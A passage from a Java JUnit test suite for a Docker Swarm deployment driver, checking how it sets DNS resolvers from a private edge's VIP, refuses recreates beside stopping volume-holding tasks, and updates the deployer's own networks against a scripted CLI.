    assertEquals(
        List.of("10.231.0.8", "9.9.9.9", "1.1.1.1"),
        dnsArguments(cli.matching("--name dev-qits-stt"), "--dns"));
  }

  @Test
  void aPrivateEdgeRecreateBehindAnOverlayEdgeReappliesNothing() {
    // The tunnel edge's VIP moves, but nobody asks it first any more: the resolver VIP is the
    // overlay edge's, before and after.
    SwarmDeploymentDriver driver = driverWithUpstreams();
    scriptOverlayEdge("10.231.0.8");
    scriptPrivateEdge("10.231.0.5");
    DeploymentDriver.ServiceSpec stt =
        shaped("qits-stt", "dev-qits-stt", DeploymentDriver.Exposure.PRIVATE);
    DeploymentDriver.ServiceSpec edge =
        shaped("qits-edge-private", "dev-qits-edge-private", DeploymentDriver.Exposure.PRIVATE);
    cli.script("--format {{.ID}} dev-qits-stt", result(1, "no such service"));
    driver.apply(stt);
    cli.script("--format {{.ID}} dev-qits-edge-private", result(1, "no such service"));
    driver.apply(edge);
    cli.script("Endpoint.VirtualIPs", result(0, PRIVATE_NET_ID + " 10.231.0.9/20\n"));
    cli.script(
        SwarmDeploymentDriver.UPDATE_STATUS_FORMAT + " dev-qits-edge-private",
        result(0, "completed||"));
    cli.calls.clear();

    driver.awaitConverged("dev-qits-edge-private", Duration.ofSeconds(5));

    assertEquals(0, cli.count("service rm"), cli.calls.toString());
  }

  @Test
  void anEmptyPreferenceListIsNoResolver() {
    // qits-3261: no private edge stands in for an empty list any more.
    SwarmDeploymentDriver driver = driverWithUpstreams();
    scriptPrivateEdge("10.231.0.5");
    driver.resolverApplications = Optional.empty();
    assertEquals(List.of(), driver.resolverApplications());
    DeploymentDriver.ServiceSpec spec = exposed(DeploymentDriver.Exposure.PRIVATE);
    List<String> argv = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));
    assertEquals(List.of(), dnsArguments(argv, "--dns"), argv.toString());
    driver.resolverApplications = Optional.of(List.of(" qits-edge-overlay ", "", "qits-edge-private"));
    assertEquals(List.of("qits-edge-overlay", "qits-edge-private"), driver.resolverApplications());
  }

  @Test
  void noPrivateEdgeOrNoUpstreamGivesNoResolverAndSaysWhy() {
    SwarmDeploymentDriver driver = driverWithUpstreams();
    scriptPrivateEdge("10.231.0.5");
    cli.script(
        "service ls -q --filter label=qits.platform.deployments.app-name=qits-edge-private",
        result(0, ""));
    DeploymentDriver.ServiceSpec spec = exposed(DeploymentDriver.Exposure.PRIVATE);

    List<String> argv = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));
    assertEquals(List.of(), dnsArguments(argv, "--dns"), "all or nothing");
    String why = driver.privateEdgeResolvers(spec).why();
    assertTrue(why.contains("exactly one swarm service"), why);

    // The edge is there, and nothing follows it: a VIP-only list would answer every public name
    // REFUSED, so it is no list at all.
    SwarmDeploymentDriver lonely = driver();
    lonely.resolvConf = resolvConf("nameserver 127.0.0.11\n").toString();
    scriptPrivateEdge("10.231.0.5");
    List<String> vipOnly = lonely.buildCreateArgv(spec, "dev-qits-gateway", lonely.collapse(spec));
    assertEquals(List.of(), dnsArguments(vipOnly, "--dns"));
    assertTrue(lonely.privateEdgeResolvers(spec).why().contains("no upstream"));
  }

  @Test
  void aFailedDerivationNamesTheEdgeApplicationAndTheCpFailureOutput() {
    // qits-2586: the private edge answers, this process's own resolv.conf names nothing besides
    // its VIP, and the resolver edge's own resolv.conf cannot even be read — `docker cp` fails. The
    // why() a production WARN now carries has to name which edge and what docker said, not just
    // "no upstream".
    SwarmDeploymentDriver driver = driver();
    driver.resolvConf = resolvConf("nameserver 127.0.0.11\n").toString();
    scriptPrivateEdge("10.231.0.5");
    cli.script(
        "label=com.docker.swarm.service.name=dev-qits-edge-private", result(0, "container0001\n"));
    cli.script("cp container0001:", result(1, "Error: No such container: container0001"));
    DeploymentDriver.ServiceSpec spec = exposed(DeploymentDriver.Exposure.PRIVATE);

    String why = driver.privateEdgeResolvers(spec).why();

    assertTrue(why.contains("resolver edges:"), why);
    assertTrue(why.contains("qits-edge-private"), why);
    assertTrue(why.contains("No such container"), why);
  }

  @Test
  void theTruncatedServiceLsIdIsResolvedToTheFullServiceNameBeforeTheTaskIsLookedUp() {
    // qits-2586: `service ls -q` answers a TRUNCATED 12-character id, while the task container's
    // own `com.docker.swarm.service.name` label carries the service's name in full — a filter
    // naming the truncated id never matches, so the driver reads the name off `service inspect`
    // first and filters the task lookup on that instead.
    SwarmDeploymentDriver driver = driver();
    driver.resolvConf = resolvConf("nameserver 127.0.0.11\n").toString();
    cli.script(
        "service ls -q --filter label=qits.platform.deployments.app-name=qits-edge-overlay",
        result(0, "abcd12345678\n"));
    cli.script(
        SwarmDeploymentDriver.SERVICE_NAME_FORMAT + " abcd12345678",
        result(0, "dev-qits-edge-overlay\n"));
    // The task lookup is answered only when it is filtered by the NAME; the truncated id would
    // never match a thing on a real daemon, and nothing here scripts that filter either.
    cli.script(
        "label=com.docker.swarm.service.name=dev-qits-edge-overlay", result(0, "overlaytask01\n"));
    cli.cpWrites = EDGE_RESOLV;

    SwarmDeploymentDriver.UpstreamDerivation derived =
        driver.derivedUpstreams(
            new SwarmDeploymentDriver.EdgeVip("10.231.0.5", null, false, "qits-edge-overlay"));

    assertEquals(List.of("192.168.188.1"), derived.servers(), derived.toString());
    assertEquals(List.of(), derived.misses(), derived.misses().toString());
    assertEquals(0, cli.count("service.id="), cli.calls.toString());
  }

  @Test
  void aLiveResolverListThatDiffersIsARecreate() {
    SwarmDeploymentDriver driver = driverWithUpstreams();
    scriptLiveNetworks(PRIVATE_NET_ID + "\n");
    scriptPrivateEdge("10.231.0.5");
    cli.script(
        SwarmDeploymentDriver.SPEC_DNS_FORMAT, result(0, "{\"Nameservers\":[\"1.1.1.1\"]}\n"));

    DeploymentDriver.ApplyResult applied = driver.apply(exposed(DeploymentDriver.Exposure.PRIVATE));

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    assertEquals(List.of("docker", "service", "rm", "dev-qits-gateway"), cli.matching("service rm"));
    assertTrue(cli.matching("service update").isEmpty(), "--dns-add does not promise the order");
    assertEquals(
        List.of("10.231.0.5", "9.9.9.9", "1.1.1.1"),
        dnsArguments(cli.matching("service create"), "--dns"));
  }

  @Test
  void theSameLiveResolverListIsAnOrdinaryUpdate() {
    SwarmDeploymentDriver driver = driverWithUpstreams();
    scriptLiveNetworks(PRIVATE_NET_ID + "\n");
    scriptPrivateEdge("10.231.0.5");
    cli.script(
        SwarmDeploymentDriver.SPEC_DNS_FORMAT,
        result(0, "{\"Nameservers\":[\"10.231.0.5\",\"9.9.9.9\",\"1.1.1.1\"]}\n"));

    driver.apply(exposed(DeploymentDriver.Exposure.PRIVATE));

    assertTrue(cli.matching("service rm").isEmpty());
    assertFalse(cli.matching("service update").isEmpty());
  }

  @Test
  void aMissingEdgeNeverRecreatesALiveServiceOverItsResolvers() {
    // Fail-safe, the network drift's stance: with no wanted list there is nothing to compare, and
    // recreating every private service into a create with no --dns would be the outage itself.
    SwarmDeploymentDriver driver = driverWithUpstreams();
    scriptLiveNetworks(PRIVATE_NET_ID + "\n");
    scriptPrivateEdge("10.231.0.5");
    cli.script(
        "service ls -q --filter label=qits.platform.deployments.app-name=qits-edge-private",
        result(0, ""));
    cli.script(
        SwarmDeploymentDriver.SPEC_DNS_FORMAT,
        result(0, "{\"Nameservers\":[\"10.231.0.5\",\"1.1.1.1\"]}\n"));

    driver.apply(exposed(DeploymentDriver.Exposure.PRIVATE));

    assertTrue(cli.matching("service rm").isEmpty());
  }

  @Test
  void theEdgesMoveReappliesOnlyThePrivateServicesBehindIt() {
    SwarmDeploymentDriver driver = driverWithUpstreams();
    scriptPrivateEdge("10.231.0.5");
    DeploymentDriver.ServiceSpec docs =
        shaped("qits-docs", "dev-qits-docs", DeploymentDriver.Exposure.PUBLIC);
    DeploymentDriver.ServiceSpec stt =
        shaped("qits-stt", "dev-qits-stt", DeploymentDriver.Exposure.PRIVATE);
    DeploymentDriver.ServiceSpec postgres =
        shaped(
            "qits-oci-postgresql-private",
            "dev-qits-oci-postgresql-private",
            DeploymentDriver.Exposure.PRIVATE);
    DeploymentDriver.ServiceSpec edge =
        shaped("qits-edge-private", "dev-qits-edge-private", DeploymentDriver.Exposure.PRIVATE);
    for (DeploymentDriver.ServiceSpec spec : List.of(docs, stt, postgres, edge)) {
      cli.script("--format {{.ID}} " + spec.wireAlias(), result(1, "no such service"));
      assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, driver.apply(spec).outcome());
    }

    // The edge was recreated: a new VIP. The three services are live, the two private ones still
    // asking the old one first.
    cli.script(
        "Endpoint.VirtualIPs", result(0, PRIVATE_NET_ID + " 10.231.0.9/20\n"));
    for (DeploymentDriver.ServiceSpec spec : List.of(docs, stt, postgres)) {
      cli.script("--format {{.ID}} " + spec.wireAlias(), result(0, "svc-" + spec.wireAlias()));
      cli.script(
          SwarmDeploymentDriver.SPEC_DNS_FORMAT + " " + spec.wireAlias(),
          result(0, "{\"Nameservers\":[\"10.231.0.5\",\"9.9.9.9\",\"1.1.1.1\"]}\n"));
    }
    cli.script(
        SwarmDeploymentDriver.UPDATE_STATUS_FORMAT + " dev-qits-edge-private",
        result(0, "completed||"));
    cli.calls.clear();

    DeploymentDriver.Convergence converged =
        driver.awaitConverged("dev-qits-edge-private", Duration.ofSeconds(5));

    assertEquals(DeploymentDriver.ConvergenceOutcome.CONVERGED, converged.outcome());
    assertEquals(1, cli.count("service rm dev-qits-stt"), cli.calls.toString());
    assertEquals(
        1, cli.count("service rm dev-qits-oci-postgresql-private"), cli.calls.toString());
    assertEquals(0, cli.count("service rm dev-qits-docs"), "a public service is not behind it");
    assertEquals(
        List.of("10.231.0.9", "9.9.9.9", "1.1.1.1"),
        dnsArguments(cli.matching("--name dev-qits-stt"), "--dns"));
  }

  @Test
  void anEdgeUpdateThatKeepsItsVipReappliesNothing() {
    SwarmDeploymentDriver driver = driverWithUpstreams();
    scriptPrivateEdge("10.231.0.5");
    DeploymentDriver.ServiceSpec stt =
        shaped("qits-stt", "dev-qits-stt", DeploymentDriver.Exposure.PRIVATE);
    DeploymentDriver.ServiceSpec edge =
        shaped("qits-edge-private", "dev-qits-edge-private", DeploymentDriver.Exposure.PRIVATE);
    cli.script("--format {{.ID}} dev-qits-stt", result(1, "no such service"));
    driver.apply(stt);
    cli.script("--format {{.ID}} dev-qits-edge-private", result(1, "no such service"));
    driver.apply(edge);
    cli.script(
        SwarmDeploymentDriver.UPDATE_STATUS_FORMAT + " dev-qits-edge-private",
        result(0, "completed||"));
    cli.calls.clear();

    driver.awaitConverged("dev-qits-edge-private", Duration.ofSeconds(5));

    assertEquals(0, cli.count("service rm"), cli.calls.toString());
    assertEquals(0, cli.count(SwarmDeploymentDriver.SPEC_DNS_FORMAT), "nobody is even asked");
  }

  @Test
  void theUpstreamsAreReadLikeTheRunnersAndTheVipLikeTheResolvers() {
    assertEquals(
        List.of("9.9.9.9", "1.1.1.1"),
        SwarmDeploymentDriver.upstreams(
            "nameserver 127.0.0.11\n# ExtServers: [host(127.0.0.53) 9.9.9.9 1.1.1.1 9.9.9.9]\n"));
    assertEquals(
        List.of("192.168.1.1", "2001:db8::1"),
        SwarmDeploymentDriver.upstreams(
            "nameserver 192.168.1.1\nnameserver ::1\nnameserver 2001:db8::1\nnameserver dns.x\n"));
    assertEquals(
        Optional.of("10.231.0.5"),
        SwarmDeploymentDriver.vipOn("a 10.0.1.4/24\nb 10.231.0.5/20\n", "b"));
    assertEquals(
        Optional.empty(), SwarmDeploymentDriver.vipOn("b 10.231.0.5/20\nb 10.231.0.6/20\n", "b"));
    assertEquals(
        List.of("10.231.0.5", "1.1.1.1"),
        SwarmDeploymentDriver.nameservers("{\"Nameservers\":[\"10.231.0.5\",\"1.1.1.1\"]}"));
    assertEquals(List.of(), SwarmDeploymentDriver.nameservers("{}"));
    assertEquals(List.of(), SwarmDeploymentDriver.nameservers("null"));
  }

  // --- D2: never recreate a volume-holding service beside its stopping task (qits-2118) --------

  /** A clock the pause seam moves, so a sixty-second deadline costs the suite nothing. */
  private static final class MutableClock extends Clock {

    private Instant now = ISSUED;

    void advance(Duration duration) {
      now = now.plus(duration);
    }

    Duration since(Instant start) {
      return Duration.between(start, now);
    }

    @Override
    public ZoneId getZone() {
      return ZoneOffset.UTC;
    }

    @Override
    public Clock withZone(ZoneId zone) {
      return this;
    }

    @Override
    public Instant instant() {
      return now;
    }
  }

  private MutableClock virtualTime(SwarmDeploymentDriver driver) {
    MutableClock clock = new MutableClock();
    driver.clock = clock;
    driver.pause = clock::advance;
    return clock;
  }

  /** {@code stopping} polls that still see the task, then none. */
  private static ContainerProcess.Result[] tasksFor(int stopping) {
    List<ContainerProcess.Result> answers = new ArrayList<>();
    for (int poll = 0; poll < stopping; poll++) {
      answers.add(result(0, "task0000000001\n"));
    }
    answers.add(result(0, ""));
    return answers.toArray(ContainerProcess.Result[]::new);
  }

  /** A postgres-like spec: stop-first, its data on a private volume, the default 30 s grace. */
  private DeploymentDriver.ServiceSpec postgresLike(List<DeploymentDriver.VolumeMount> volumes) {
    return shaped(
        "qits-gateway",
        "dev-qits-gateway",
        DeploymentDriver.Exposure.PUBLIC,
        DeploymentDriver.UpdateOrder.STOP_FIRST,
        volumes);
  }

  private static final DeploymentDriver.VolumeMount DATA =
      new DeploymentDriver.VolumeMount("qits-gateway-data", "/var/lib/postgresql", false);

  @Test
  void theStopDeadlineIsTheGracePlusThirtySeconds() {
    assertEquals(
        Duration.ofSeconds(60), SwarmDeploymentDriver.drainDeadline(postgresLike(List.of(DATA))));
  }

  @Test
  void tasksGoneAtTwelveSecondsOnAPostgresLikeSpecIsACreate() {
    SwarmDeploymentDriver driver = driver();
    MutableClock clock = virtualTime(driver);
    Instant start = clock.instant();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("ContainerSpec.Mounts", result(0, ""));
    cli.script("ps --quiet", tasksFor(12));

    DeploymentDriver.ApplyResult applied = driver.apply(postgresLike(List.of(DATA)));

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    assertFalse(cli.matching("service create").isEmpty());
    assertEquals(Duration.ofSeconds(12), clock.since(start), "it waited until the task was gone");
  }

  @Test
  void aTaskStillThereAtTheDeadlineWithAPrivateVolumeIsREFUSEDAndNothingIsCreated() {
    SwarmDeploymentDriver driver = driver();
    MutableClock clock = virtualTime(driver);
    Instant start = clock.instant();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("ContainerSpec.Mounts", result(0, ""));
    cli.script("ps --quiet", result(0, "task0000000001\n"));

    DeploymentDriver.ApplyResult applied = driver.apply(postgresLike(List.of(DATA)));

    assertEquals(DeploymentDriver.ApplyOutcome.REFUSED, applied.outcome());
    assertEquals(
        "dev-qits-gateway is still stopping after 60s; not creating beside it on qits-gateway-data",
        applied.detail());
    assertFalse(cli.matching("service rm").isEmpty(), "the service is gone, and stays gone");
    assertTrue(cli.matching("service create").isEmpty(), "never a second writer on the volume");
    assertEquals(Duration.ofSeconds(60), clock.since(start));
  }

  @Test
  void aTaskStillThereAtTheDeadlineWithoutAPrivateVolumeIsStillACreate() {
    // No volume of its own: the network drift recreates it, and an overlap of a stateless task
    // costs nothing. A SHARED volume is not this application's store either.
    SwarmDeploymentDriver driver = driver();
    virtualTime(driver);
    scriptLiveNetworks("flatnetid0000000000000001\n");
    cli.script("ps --quiet", result(0, "task0000000001\n"));

    DeploymentDriver.ApplyResult applied = driver.apply(exposed(DeploymentDriver.Exposure.PRIVATE));
    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    assertFalse(cli.matching("service create").isEmpty());

    SwarmDeploymentDriver shared = driver();
    virtualTime(shared);
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("ContainerSpec.Mounts", result(0, ""));
    cli.script("ps --quiet", result(0, "task0000000001\n"));
    DeploymentDriver.ApplyResult sharedOnly =
        shared.apply(
            postgresLike(
                List.of(new DeploymentDriver.VolumeMount("qits_shared_m2", "/m2", true, true))));
    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, sharedOnly.outcome());
    assertFalse(cli.matching("service create").isEmpty());
  }

  @Test
  void theSeedTwinFollowsTheSameRule() {
    SwarmDeploymentDriver driver = driver();
    virtualTime(driver);
    cli.script("--format {{.ID}} dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(0, "twin123"));
    cli.script("ps --quiet", result(0, "task0000000001\n"));

    DeploymentDriver.ApplyResult applied = driver.apply(postgresLike(List.of(DATA)));

    assertEquals(DeploymentDriver.ApplyOutcome.REFUSED, applied.outcome());
    assertEquals(
        "qits_dev-qits-gateway is still stopping after 60s; not creating beside it on"
            + " qits-gateway-data",
        applied.detail());
    assertTrue(cli.matching("service create").isEmpty());

    SwarmDeploymentDriver stateless = driver();
    virtualTime(stateless);
    cli.script("--format {{.ID}} dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(0, "twin123"));
    cli.script("ps --quiet", result(0, "task0000000001\n"));
    assertEquals(
        DeploymentDriver.ApplyOutcome.APPLIED, stateless.apply(postgresLike(List.of())).outcome());
    assertFalse(cli.matching("service create").isEmpty());

    SwarmDeploymentDriver drained = driver();
    virtualTime(drained);
    cli.script("--format {{.ID}} dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(0, "twin123"));
    cli.script("ps --quiet", tasksFor(12));
    assertEquals(
        DeploymentDriver.ApplyOutcome.APPLIED, drained.apply(postgresLike(List.of(DATA))).outcome());
  }

  // --- D3: the deployer changes its own networks (qits-2119) -----------------------------------

  /** This process is a task of dev-qits-gateway, which is live on {@code liveTargets}. */
  private SwarmDeploymentDriver selfOn(SwarmDeploymentDriver driver, String liveTargets) {
    driver.hostnameFile = hostnameFile("task-container-id");
    scriptLiveNetworks(liveTargets);
    cli.script("Config.Labels", result(0, "dev-qits-gateway"));
    return driver;
  }

  @Test
  void aSelfMoveFromPublicToPrivateIsOneUpdateCarryingTheAddAndTheRemove() {
    // qits-2119, kept by qits-2174: the deployer goes from qits-net to qits-private in ONE update
    // carrying both flags, never two updates with a bridged state between them.
    SwarmDeploymentDriver driver = selfOn(driver(), "flatnetid0000000000000001\n");

    DeploymentDriver.ApplyResult applied = driver.apply(exposed(DeploymentDriver.Exposure.PRIVATE));

    assertEquals(DeploymentDriver.ApplyOutcome.HANDED_OFF, applied.outcome());
    assertEquals(1, cli.count("service update"), cli.calls.toString());
    List<String> update = cli.matching("service update");
    assertEquals(List.of("name=qits-private"), dnsArguments(update, "--network-add"));
    assertEquals(List.of("qits-net"), dnsArguments(update, "--network-rm"));
    assertTrue(
        update.containsAll(List.of("--label-add", "qits.platform.deployments.placement=qits-private")),
        "it labels itself the same way: " + update);
    assertEquals("dev-qits-gateway", update.get(update.size() - 1), "the target stays last");
    assertTrue(cli.matching("service rm").isEmpty());
  }

  @Test
  void aSelfOnALeftoverNetworkLeavesItInTheSameUpdate() {
    SwarmDeploymentDriver driver =
        selfOn(driver(), "flatnetid0000000000000001\nplatformnetid000000000003\n");
    cli.script(
        "network inspect --format {{.Name}} platformnetid000000000003",
        result(0, "qits-platform\n"));

    driver.apply(spec());

    List<String> update = cli.matching("service update");
    assertEquals(List.of("qits-platform"), dnsArguments(update, "--network-rm"));
    assertEquals(List.of(), dnsArguments(update, "--network-add"));
  }


  @Test
  void aSelfMoveFromBothToPrivateRemovesTheFlatNetwork() {
    SwarmDeploymentDriver driver =
        selfOn(driver(), "flatnetid0000000000000001\n" + PRIVATE_NET_ID + "\n");

    driver.apply(exposed(DeploymentDriver.Exposure.PRIVATE));

    List<String> update = cli.matching("service update");
    assertEquals(List.of("qits-net"), dnsArguments(update, "--network-rm"));
    assertEquals(List.of(), dnsArguments(update, "--network-add"));
  }

  @Test
  void anUnchangedSelfStatesNoNetworks() {
    SwarmDeploymentDriver driver = selfOn(driver(), "flatnetid0000000000000001\n");

    driver.apply(spec());

    List<String> update = cli.matching("service update");
    assertEquals(List.of(), dnsArguments(update, "--network-add"));
    assertEquals(List.of(), dnsArguments(update, "--network-rm"));
  }

  @Test
  void aSelfAddCarriesItsAliasesAndItsResolvers() {
    SwarmDeploymentDriver driver = selfOn(driverWithAnAlias(), "flatnetid0000000000000001\n");
    driver.resolvConf = resolvConf("nameserver 1.1.1.1\n").toString();
    scriptPrivateEdge("10.231.0.5");
    cli.script(SwarmDeploymentDriver.SPEC_DNS_FORMAT, result(0, "{}\n"));

    driver.apply(exposed(DeploymentDriver.Exposure.PRIVATE));

    List<String> update = cli.matching("service update");
    assertEquals(
        List.of("name=qits-private,alias=registry.dev.localhost"),
        dnsArguments(update, "--network-add"));
    assertEquals(List.of("10.231.0.5", "1.1.1.1"), dnsArguments(update, "--dns-add"));
    assertEquals(List.of(), dnsArguments(update, "--dns-rm"), "it had none");
  }

  @Test
  void aNonSelfServiceThatChangesItsNetworksIsStillRecreated() {
    SwarmDeploymentDriver driver = driver();
    scriptLiveNetworks("flatnetid0000000000000001\n");

    driver.apply(exposed(DeploymentDriver.Exposure.PRIVATE));

    assertEquals(List.of("docker", "service", "rm", "dev-qits-gateway"), cli.matching("service rm"));
    assertTrue(cli.matching("--network-add").isEmpty(), "only the deployer moves in place");
  }

  // --- qits-2586: a minimal resolver delta, a derived upstream, no private create without one --

  @Test
  void aSelfUpdateRemovesOnlyTheUnwantedResolverAndAddsOnlyTheMissingOne() {
    // docker applies --dns-add, then --dns-rm (a removal wins), then sorts: a server named by both
    // lists is lost. Live [old VIP, upstream] to wanted [new VIP, upstream] once lost the upstream
    // and left the deployer resolving through the VIP alone.
    SwarmDeploymentDriver driver = selfOn(driver(), PRIVATE_NET_ID + "\n");
    driver.resolvConf =
        resolvConf("nameserver 127.0.0.11\n# ExtServers: [10.231.0.5 192.168.188.1]\n").toString();
    scriptPrivateEdge("10.231.0.5");
    cli.script(
        SwarmDeploymentDriver.SPEC_DNS_FORMAT,
        result(0, "{\"Nameservers\":[\"10.231.0.8\",\"192.168.188.1\"]}\n"));

    DeploymentDriver.ApplyResult applied = driver.apply(exposed(DeploymentDriver.Exposure.PRIVATE));

    assertEquals(DeploymentDriver.ApplyOutcome.HANDED_OFF, applied.outcome());
    List<String> update = cli.matching("service update");
    assertEquals(List.of("10.231.0.8"), dnsArguments(update, "--dns-rm"), update.toString());
    assertEquals(List.of("10.231.0.5"), dnsArguments(update, "--dns-add"), update.toString());
  }

  @Test
  void aSelfUpdateWhoseResolversAreTheSameSetInAnotherOrderStatesNone() {
    // The CLI sorts the list anyway, so a delta could not restore the order; the order is
    // checkSelfResolverOrder's to report.
    SwarmDeploymentDriver driver = selfOn(driver(), PRIVATE_NET_ID + "\n");
    driver.resolvConf =
        resolvConf("nameserver 127.0.0.11\n# ExtServers: [192.168.188.1]\n").toString();
    scriptPrivateEdge("10.231.0.5");
    cli.script(
        SwarmDeploymentDriver.SPEC_DNS_FORMAT,
        result(0, "{\"Nameservers\":[\"192.168.188.1\",\"10.231.0.5\"]}\n"));

    driver.apply(exposed(DeploymentDriver.Exposure.PRIVATE));

    List<String> update = cli.matching("service update");
    assertFalse(update.isEmpty(), cli.calls.toString());
    assertEquals(List.of(), dnsArguments(update, "--dns-rm"));
    assertEquals(List.of(), dnsArguments(update, "--dns-add"));
  }

  /** A VIP-only resolv.conf of the deployer's own: the state that has no upstream to hand on. */
  private static String vipOnlyResolvConf() {
    return resolvConf("nameserver 127.0.0.11\n# ExtServers: [10.231.0.5]\n").toString();
  }

  private static final String EDGE_TASKS = "status=running";

  private static final String EDGE_RESOLV =
      "nameserver 127.0.0.11\n# ExtServers: [host(127.0.0.53) 192.168.188.1]\n";

  /** The private edge's one running task here, whose resolv.conf {@code docker cp} hands back. */
  private void scriptEdgeTask(String resolvConfText) {
    cli.script(EDGE_TASKS, result(0, "edgecontainer01\n"));
    cli.cpWrites = resolvConfText;
  }

  @Test
  void aVipOnlyResolvConfDerivesTheUpstreamFromTheEdgesOwnResolvConf() {
    SwarmDeploymentDriver driver = driver();
    driver.resolvConf = vipOnlyResolvConf();
    scriptPrivateEdge("10.231.0.5");
    scriptEdgeTask(EDGE_RESOLV);
    DeploymentDriver.ServiceSpec spec = exposed(DeploymentDriver.Exposure.PRIVATE);

    List<String> argv = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));

    assertEquals(
        List.of("10.231.0.5", "192.168.188.1"),
        dnsArguments(argv, "--dns"),
        "the VIP, then the edge's upstream; host(127.0.0.53) is loopback and dropped: " + argv);
    assertEquals(
        List.of(
            "docker",
            "ps",
            "--filter",
            "label=com.docker.swarm.service.name=dev-qits-edge-private",
            "--filter",
            "status=running",
            "--format",
            "{{.ID}}"),
        cli.matching(EDGE_TASKS));
    List<String> copied = cli.matching("docker cp");
    assertEquals("edgecontainer01:/etc/resolv.conf", copied.get(2), copied.toString());
    assertFalse(Files.exists(Path.of(copied.get(3))), "the temp file is deleted afterwards");

    // A burst of applies reuses the answer for the same VIP.
    driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));
    assertEquals(1, cli.count("docker cp"), cli.calls.toString());
  }

  @Test
  void theEdgeIsNotAskedWhenTheResolvConfNamesAnUpstream() {
    SwarmDeploymentDriver driver = driverWithUpstreams();
    scriptPrivateEdge("10.231.0.5");
    scriptEdgeTask(EDGE_RESOLV);
    DeploymentDriver.ServiceSpec spec = exposed(DeploymentDriver.Exposure.PRIVATE);

    List<String> argv = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));

    assertEquals(List.of("10.231.0.5", "9.9.9.9", "1.1.1.1"), dnsArguments(argv, "--dns"));
    assertEquals(0, cli.count(EDGE_TASKS), cli.calls.toString());
    assertEquals(0, cli.count("docker cp"), cli.calls.toString());
  }

  @Test
  void aSelfUpdateWithAVipOnlyResolvConfAddsTheDerivedUpstreamAlone() {
    SwarmDeploymentDriver driver = selfOn(driver(), PRIVATE_NET_ID + "\n");
    driver.resolvConf = vipOnlyResolvConf();
    scriptPrivateEdge("10.231.0.5");
    scriptEdgeTask(EDGE_RESOLV);
    cli.script(
        SwarmDeploymentDriver.SPEC_DNS_FORMAT, result(0, "{\"Nameservers\":[\"10.231.0.5\"]}\n"));

    DeploymentDriver.ApplyResult applied = driver.apply(exposed(DeploymentDriver.Exposure.PRIVATE));

    assertEquals(DeploymentDriver.ApplyOutcome.HANDED_OFF, applied.outcome());
    List<String> update = cli.matching("service update");
    assertEquals(List.of("192.168.188.1"), dnsArguments(update, "--dns-add"), update.toString());
    assertEquals(List.of(), dnsArguments(update, "--dns-rm"), update.toString());
  }

  @Test
  void aPrivateRecreateWhoseUpstreamCannotBeDerivedIsRefusedAndTheLiveServiceKept() {
    // Network drift would recreate it, and the create would carry no --dns: refused before the
    // service is removed, so what works keeps working. Three ways the derivation comes up empty.
    for (String failure : List.of("no running task", "cp refused", "loopback only")) {
      SwarmDeploymentDriver driver = driver();
      driver.resolvConf = vipOnlyResolvConf();
      scriptLiveNetworks("flatnetid0000000000000001\n");
      scriptPrivateEdge("10.231.0.5");
      switch (failure) {
        case "cp refused" -> {
          cli.script("docker cp", result(1, "Error: No such container"));
          scriptEdgeTask(EDGE_RESOLV);
        }
        case "loopback only" -> scriptEdgeTask("nameserver 127.0.0.11\n");
        default -> {}
      }

      DeploymentDriver.ApplyResult applied =
          driver.apply(exposed(DeploymentDriver.Exposure.PRIVATE));

      assertEquals(DeploymentDriver.ApplyOutcome.REFUSED, applied.outcome(), failure);
      assertTrue(applied.detail().contains("resolver edge's resolv.conf"), applied.detail());
      assertEquals(0, cli.count("service rm"), failure + ": " + cli.calls);
      assertEquals(0, cli.count("service create"), failure + ": " + cli.calls);
    }

    // A first create in the same state is refused the same way.
    SwarmDeploymentDriver fresh = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    scriptPrivateEdge("10.231.0.5");
    assertEquals(
        DeploymentDriver.ApplyOutcome.REFUSED,
        fresh.apply(exposed(DeploymentDriver.Exposure.PRIVATE)).outcome());
    assertEquals(0, cli.count("service create"), cli.calls.toString());
  }

  @Test
  void aMissingEdgeStillCreatesAPrivateServiceWithNoResolver() {
    // The bootstrap: no edge yet, so no VIP — today's WARN and a create with no --dns.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    scriptPrivateEdge("10.231.0.5");
    cli.script(
        "service ls -q --filter label=qits.platform.deployments.app-name=qits-edge-private",
        result(0, ""));

    DeploymentDriver.ApplyResult applied = driver.apply(exposed(DeploymentDriver.Exposure.PRIVATE));

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    List<String> create = cli.matching("service create");
    assertFalse(create.isEmpty(), cli.calls.toString());
    assertEquals(List.of(), dnsArguments(create, "--dns"));
  }

  @Test
  void aSelfUpdateWithTheEdgeAndNoUpstreamIsNotRefusedAndStatesNoResolvers() {
    // The deployer must still be able to ship its own fix.
    SwarmDeploymentDriver driver = selfOn(driver(), PRIVATE_NET_ID + "\n");
    scriptPrivateEdge("10.231.0.5");
    cli.script(
